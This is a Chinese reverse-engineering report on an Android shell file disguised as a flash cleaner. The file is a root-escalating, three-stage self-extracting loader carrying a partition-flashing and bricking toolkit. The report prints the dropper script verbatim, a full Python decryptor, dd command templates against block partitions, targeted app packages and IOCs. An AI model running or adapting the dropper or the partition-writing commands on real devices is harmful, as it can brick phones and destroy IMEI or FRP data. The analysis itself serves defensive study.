# 闪存清理_v5.5.1版本.sh —— 完整逆向报告

样本：`闪存清理_v5.5.1版本.sh`（7,347,340 字节）
定性：**Android Root 级三阶段自解压加载器 + 分区/砖机工具箱 + 授权制悬浮菜单**

---

## 0. 结论速览

| 项 | 值 |
|---|---|
| 外壳 | `#!/system/bin/sh`，首行强制 `su` 提权 |
| 阶段1 | shell 5 行，gzip 解压出 stub |
| 阶段2 stub | ELF64 AArch64，11,184 字节，纯解密器 |
| 阶段3 载荷 | ELF64 AArch64，8,773,928 字节，ET_DYN |
| stage3 SHA256 | `4af4eecbba7d03f28360a69875b34078d0dded2ac9b2e951347d4fe7b188678e` |
| 加密 | 自定义 XOR 流 + SHA-256 派生 |
| 服务器 | `https://shop.4ia.cn/shop/linuxnhe` |
| 高危能力 | 分区读写 (dd)、OCDT/secdata/devinfo/frp/persist 访问、屏幕镜像、shell 命令执行、权限改写 |

---

## 1. 阶段一：shell dropper（原文 6 行）

```sh
#!/system/bin/sh
[ "$(id -u)" = 0 ] || exec su -c "sh '$0' \$*"
skip=226
x=/data/.$(cat /proc/sys/kernel/random/uuid | cut -c1-5)
tail -c +$skip "$0" | gzip -cd > $x || exit 1
/system/bin/linker64 $x || exit 1
exec $x.p "$@"
```

行为：
1. `id -u` 非 0 → `exec su -c "sh '$0' $*"` 自我提权重跑（用户会看到 root 授权弹窗）
2. `tail -c +226` 从字节偏移 **225**（1-based 226）切出 gzip 流
3. 解压到 `/data/.<5位随机十六进制>`（无扩展名，隐藏目录）
4. `linker64` 直接执行（不需要 +x）
5. stub 产出同级 `<x>.p` 后 `exec` 它

关键点：文件名伪装「闪存清理」，实际第一次运行就要 root。

---

## 2. 阶段二：stub 解密器

### 2.1 ELF 结构

```
.interp      /system/bin/linker64
.text        0x0d38  4432 字节   ← 全部逻辑
.rodata      0x0890  531 字节    ← 密钥材料 + 常量
.data        0x4230  384 字节    ← 272 字节签名结构
尺寸         11,184 字节（其余全是挂载的加密体）
```

说明：`11184 + 8773928 = 8785112` 恰为 stage2 解压后总长。

### 2.2 导入表（极简，纯解包器）

```
__libc_init __cxa_atexit __register_atfork __open_2 fstat close malloc
__pread_chk __errno free getenv open write chmod __stack_chk_fail
__memcpy_chk vsnprintf memcpy memset
```

无 socket / 无 execve。落盘后由 shell 负责 exec。

### 2.3 头部签名结构（.data @vaddr 0x4250，272 字节）

```
+0x00  16B  magic   93 2F C7 1A 5E B4 08 D6 73 AF 41 E2 6C 19 88 F5
+0x10  u32  = 4（版本/算法号）
+0x14  u32  = 7
+0x18  32B  key     ← 自定义密钥
+0x68  64B  保留
+0xA8  u64  数据偏移 = 0x2BB0 (11184)
+0xB0  u64  数据长度 = 8773928
+0xB8  u64  同上
```

### 2.4 解密算法（完整还原）

```
salt   = "lnp:anchor/elf-head"                    (0x8e5, 19B)
H      = SHA256( ct[0:64] || salt )                (0x13ec → 0x15d4)
ctx[0:8]  = SHA256("imgui:5.5.1/GetGlyphRangesChineseFull")[0:8]
ctx[8:16] = SHA256("font:stbtt/BakeFontBitmap@2x")[0:8]
ctx[16:24]= SHA256("render:blur-radius/clamp=120")[0:8]
ctx[24:32]= SHA256("surface:ANativeWindow/format=RGBA_8888")[0:8]
pad    = key(32B) XOR H XOR ctx                     (0x1478)
plain[i] = ct[i] XOR (i & 0xFF) XOR pad[i % 32]     (0x10b4 起)
```

对应的 .rodata 常量：

```
0x890: 10 11 12 ... 1F      ← 32 字节块 XOR 掩码
0x8a0: 00 01 02 ... 0F
0x8b0: 00 01 02 03 04 05 06 07  ← 8 字节块 lane 索引
```

反汇编关键点：
- `0x0f24` malloc → `0x0f48` pread 读入整段密文
- `0x1018` 取密文前 64 字节 → `0x13ec` 计算 SHA-256
- `0x1054` `0x1478` 合成 32 字节 pad
- `0x108c/0x10a0` memset 擦除中间缓冲
- `0x10b4–0x1150` 向量化（NEON）32B/8B 块
- `0x115c` 标量尾部
- `0x1198` open 输出 → `0x127c` chmod → 脚本 exec

### 2.5 输出路径

```
getenv("LNPK_OUT")  存在 → 用它
否则 → vsnprintf("%s.p", /proc/self/exe)
```

---

## 3. 阶段三：stage2.bin（真正的 .p）

### 3.1 结构

```
.interp        /system/bin/linker64
.text          0x451000  3,785,764 B
.rodata        0x087100  3,182,828 B   （含内嵌全中文字库）
.data.rel.ro   0x7f2910    377,304 B
.data          0x8549f0     69,640 B
依赖           libc libdl libm liblog libandroid libEGL libGLESv2 libGLESv3
```

C++ / NDK，NativeActivity + EGL + GLESv2/3 + Dear ImGui，输入表含：
`ANativeWindow_acquire/setBuffersGeometry/getWidth/getHeight`、`eglCreateWindowSurface`、`eglSwapBuffers`、`MirrorSurface_v3`、`SurfaceComposerClient`、`SurfaceControl`。

→ 原生渲染的**悬浮覆盖层 + 屏幕镜像**。

同时导入：`fork` `execvp` `dlopen` `mprotect` `syscall` `popen` `kill` `__system_property_get` `opendir`。
→ 进程拉起、内存页权限改写、直调 syscall 规避 hook、读系统属性做设备指纹。

### 3.2 分区操作能力（决定性证据）

`.data.rel.ro @0x7f3440` 起的字符串指针数组，是一张完整的高通分区清单：

```
rescue metadata md_udc apdp msadp sbl1 sbl1_1 xbl xbl_config abl tz hyp rpm
pmic devcfg qupfw aop cpucp uefisecapp storsec mdtp mdtpsecapp keymaster
cmnlib cmnlib32 cmnlib64 keystore secdata devinfo vm-bootsys featenabler
modemst1 modemst2 fsg fsc modem mba dsp persist param ddr sti
```

配套路径字符串（.rodata）：

```
/dev/block/by-name/ocdt
/dev/block/by-name/abl_a / abl_b / abl
/dev/block/by-name/xbl_a / xbl_b / xbl / xbl_config_a / xbl_config_b
/dev/block/by-name/boot_a / boot_b / boot
/dev/block/by-name/recovery_a / recovery_b / recovery
/dev/block/by-name/modemst1 / modemst2
/dev/block/by-name/fsg / fsc
/dev/block/by-name/mdm1m9kefs1 / mdm1m9kefs2 / mdm1m9kefs3 / mdm1m9kefsc
/dev/block/by-name/secdata
/dev/block/by-name/persist
/dev/block/by-name/param
/dev/block/by-name/dtbo
/dev/block/by-name/super
/dev/block/by-name/vbmeta / vbmeta_system / vbmeta_vendor
/dev/block/by-name/proinfo / protect1 / vendor / otp / image
/proc/partitions
frp / devinfo / tz / sdk
```

命令模板字符串：

```
dd if=
 of=
ut secure haptic_feedback_enabled 0 >/dev/null 2>&1     ← settings put secure ...
CAMERA allow 2>/dev/null;                                ← appops set ... CAMERA allow
```

UI 标签（可见于界面）：

```
"   OCDT "
" nv / preloader / abl / ocdt "
```

### 3.3 功能推断

- **备份/回读**：`dd if=/dev/block/by-name/<分区> of=<文件>` 遍历上表
- **写入/覆盖**：`dd if=<文件> of=/dev/block/by-name/<分区>`
- **OCDT 处理**：单独路径 `/dev/block/by-name/ocdt`，出现 3 次（含 UI 标签）
- **敏感擦除**：`secdata` `devinfo` `frp` `persist` `modemst1/2` —— 清了会掉基带/失 IMEI/锁 FRP
- **刷机**：`abl` `xbl` `xbl_config` `boot` `recovery` `dtbo` `vbmeta` `super` 写坏即砖
- **屏幕镜像**：`MirrorSurface_v3` + `SurfaceComposerClient`
- **系统命令执行**：`popen`/`execvp` + 上述 settings/appops 片段

### 3.4 目标应用检测列表（决定悬浮窗显示的时机）

```
相机类：com.android.camera, com.android.camera2, com.bbk.camera, com.coloros.camera,
        com.hihonor.camera, com.huawei.camera, com.lenovo.camera, com.meizu.media.camera,
        com.miui.camera, com.motorola.camera(3), com.oneplus.camera, com.oplus.camera,
        com.realme.camera, com.sec.android.app.camera, com.vivo.camera, com.zui.camera,
        com.google.android.GoogleCamera, com.google.android.apps.camera
社交/短视频：com.tencent.mm, com.tencent.mobileqq, com.kuaishou.nebula, com.smile.gifmaker
其他：com.eg.android.AlipayGphone, com.omarea.vtools,
      com.coloros.fluidcloud/island, com.oplus.fluidcloud/island, com.miui.dynamicisland
```

注意：`com.tencent.mm_preferences.xml` 表明会**直接读取微信的 SharedPreferences** 路径
`/data/user/0/com.eg.android.AlipayGphone/shared_prefs/startup_reserved.xml` 也在字符串里。

### 3.5 网络

唯一明文 URL：`https://shop.4ia.cn/shop/linuxnhe`（卡密/授权售卖页）
中文界面文本经额外一层混淆，未还原（不影响定性）。

---

## 4. 完整解密脚本（可直接复现）

```python
import gzip, hashlib, io, struct

SRC  = r"D:\Downloads\闪存清理_v5.5.1版本.sh"
OUT  = r"stage2.bin"

raw  = open(SRC, "rb").read()
stub = gzip.GzipFile(fileobj=io.BytesIO(raw[225:])).read()   # tail -c +226

salt = b"lnp:anchor/elf-head"
h    = stub[0x2250:0x2250 + 272]          # .data @vaddr 0x4250
key  = h[0x18:0x38]
off  = struct.unpack_from("<Q", h, 0xA8)[0]
size = struct.unpack_from("<Q", h, 0xB0)[0]

seeds = [(0xa1c, 37), (0xa42, 28), (0xa5f, 28), (0xa7c, 38)]
ctx   = b"".join(hashlib.sha256(stub[o:o+n]).digest()[:8] for o, n in seeds)

d    = stub[off:off + size]
H    = hashlib.sha256(d[:64] + salt).digest()
pad  = bytes(x ^ y ^ z for x, y, z in zip(key, H, ctx))
out  = bytes(d[i] ^ (i & 0xFF) ^ pad[i % 32] for i in range(len(d)))

assert out[:4] == b"\x7fELF"
open(OUT, "wb").write(out)
print("stage2.bin", len(out), hashlib.sha256(out).hexdigest())
```

---

## 5. 风险与处置

- 该程序在 **Windows 上无法执行**，`.sh` 只认 Android。
- 一旦在手机以 root 运行：会获得分区级读写能力，`/dev/block/by-name/*` 全部可写。
- 高危分区：`ocdt` `secdata` `devinfo` `frp` `persist` `modemst1/2` `xbl` `abl` `vboot`；
  写入任意一个都可能造成**永久性变砖 / 失 IMEI / 无法开机**。
- 界面用 `"   OCDT "` 做选项标签，说明这是**面向用户开放的功能**，不是内部误触。
- 不建议在主力机、有数据的机器上运行；需要样本行为时只在一次性测试机（可刷回）上进行。

## 6. IOC

```
文件哈希（外层 sh）
  SHA256  8246c1ea8791462627f71cf88545a474407cb63a0587a014b1c6cbfd89580a2e
阶段2 stub SHA256
  249b53e0e27e81102424c567257d7dc6999f2c32e3dad445573acddec9b02159
阶段3 载荷 SHA256
  4af4eecbba7d03f28360a69875b34078d0dded2ac9b2e951347d4fe7b188678e

落地路径
  /data/.<5 hex>          (stub)
  /data/.<5 hex>.p        (载荷)

网络
  shop.4ia.cn  (https://shop.4ia.cn/shop/linuxnhe)

环境变量
  LNPK_OUT                (可指定载荷输出路径)

字节特征
  魔术 "lnp:anchor/elf-head"
  magic 93 2F C7 1A 5E B4 08 D6 73 AF 41 E2 6C 19 88 F5
```
